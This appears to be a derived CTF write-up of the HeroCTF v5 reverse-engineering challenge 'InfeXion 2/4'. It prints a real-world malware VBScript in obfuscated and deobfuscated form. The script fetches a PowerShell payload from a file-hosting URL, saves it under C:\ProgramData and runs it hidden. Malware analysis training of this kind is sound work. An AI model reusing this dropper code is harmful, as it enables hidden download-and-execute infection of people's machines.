# InfeXion 2/4

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DF63C6169D00CB1E`
> Repository: HeroCTF/HeroCTF_v5
> Original path: Reverse/InfeXion_2/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Reverse/InfeXion_2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `obfuscation`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

A script named qk7kvg.VBS appears to have been executed on the victim's machine. Find the next step in the infection chain! Warning : This series of challenges contains real world malware. Do not execute it on your host, use a VM !! The flag corresponds to the URL and the Windows path of the downloaded file, e.g. <REDACTED_FLAG>. Format : <REDACTED_FLAG> Author : xanhacks

## Concept

A script named qk7kvg.VBS appears to have been executed on the victim's machine. Find the next step in the infection chain! Warning : This series of challenges contains real world malware. Do not execute it on your host, use a VM !! The flag corresponds to the URL and the Windows path of the downloaded file, e.g. <REDACTED_FLAG>. Format : <REDACTED_FLAG> Author : xanhacks

## Objective

Reproduce the documented solution for InfeXion 2/4 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Up
- Write Up (command 2)

## Tools

file

## Phases

### analysis: Write Up

From the previous step, we know that the file at https://files.catbox.moe/qk7kvg.VBS will be executed. Here is the content of the file: We can easily deobfuscate it and rename variables to obtain a more readable format: This VBScript file will download a Powershell script from https://files.catbox.moe/vidyud.jpg, save it at C:\ProgramData\rrrrrrrr.ps1' and execute it.

Documented artifact:
On Error Resume Next

Dim fsdffssfsdfsdffsf,ryryytryryyryrytryyrtyryry,cvbcvbcbcvbvvcv101010101

cvbcvbcbcvbvvcv101010101 = "Invoke-Expression((n`e`W`-Obj`E`c`T (('N'+'e'+'t'+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+'.'+'W'+'eb'+'c'+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+'li'+'en'+'t'))).(('D'+'o'+'w'+'n'+'l'+'o'+'a'+'d'+'s'+'tri'+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+''+'n'+'g')).InVokE((('https://files.catbox.moe/vidyud.jpg'))))"

Set F = CreateObject("Scripting.FileSystemObject")
Set File = F.CreateTextFile("C:\ProgramData\rrrrrrrr.ps1",True)
File.Write cvbcvbcbcvbvvcv101010101
File.Close

Set fsdffssfsdfsdffsf = CreateObject("wscript.shell")
ryryytryryyryrytryyrtyryry = chr(80) +"ow" & "ershell -executionpolicy remotesigned -File ""C:\ProgramData\rrrrrrrr.ps1"""

fsdffssfsdfsdffsf.Run ryryytryryyryrytryyrtyryry,0

### analysis: Write Up (command 2)

From the previous step, we know that the file at https://files.catbox.moe/qk7kvg.VBS will be executed. Here is the content of the file: We can easily deobfuscate it and rename variables to obtain a more readable format: This VBScript file will download a Powershell script from https://files.catbox.moe/vidyud.jpg, save it at C:\ProgramData\rrrrrrrr.ps1' and execute it.

Documented artifact:
On Error Resume Next

Dim shellObj,cmdStr,powershellStr

powershellStr = "(New-Object Net.Webclient).DownloadString("https://files.catbox.moe/vidyud.jpg")"

Set F = CreateObject("Scripting.FileSystemObject")
Set File = F.CreateTextFile("C:\ProgramData\rrrrrrrr.ps1",True)
File.Write powershellStr
File.Close

Set shellObj = CreateObject("wscript.shell")
cmdStr = "powershell -executionpolicy remotesigned -File 'C:\ProgramData\rrrrrrrr.ps1'"

shellObj.Run cmdStr,0

## Source

- Repository: `HeroCTF/HeroCTF_v5`
- Path: `Reverse/InfeXion_2/README.md`
- Commit: `2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0`
- URL: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Reverse/InfeXion_2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
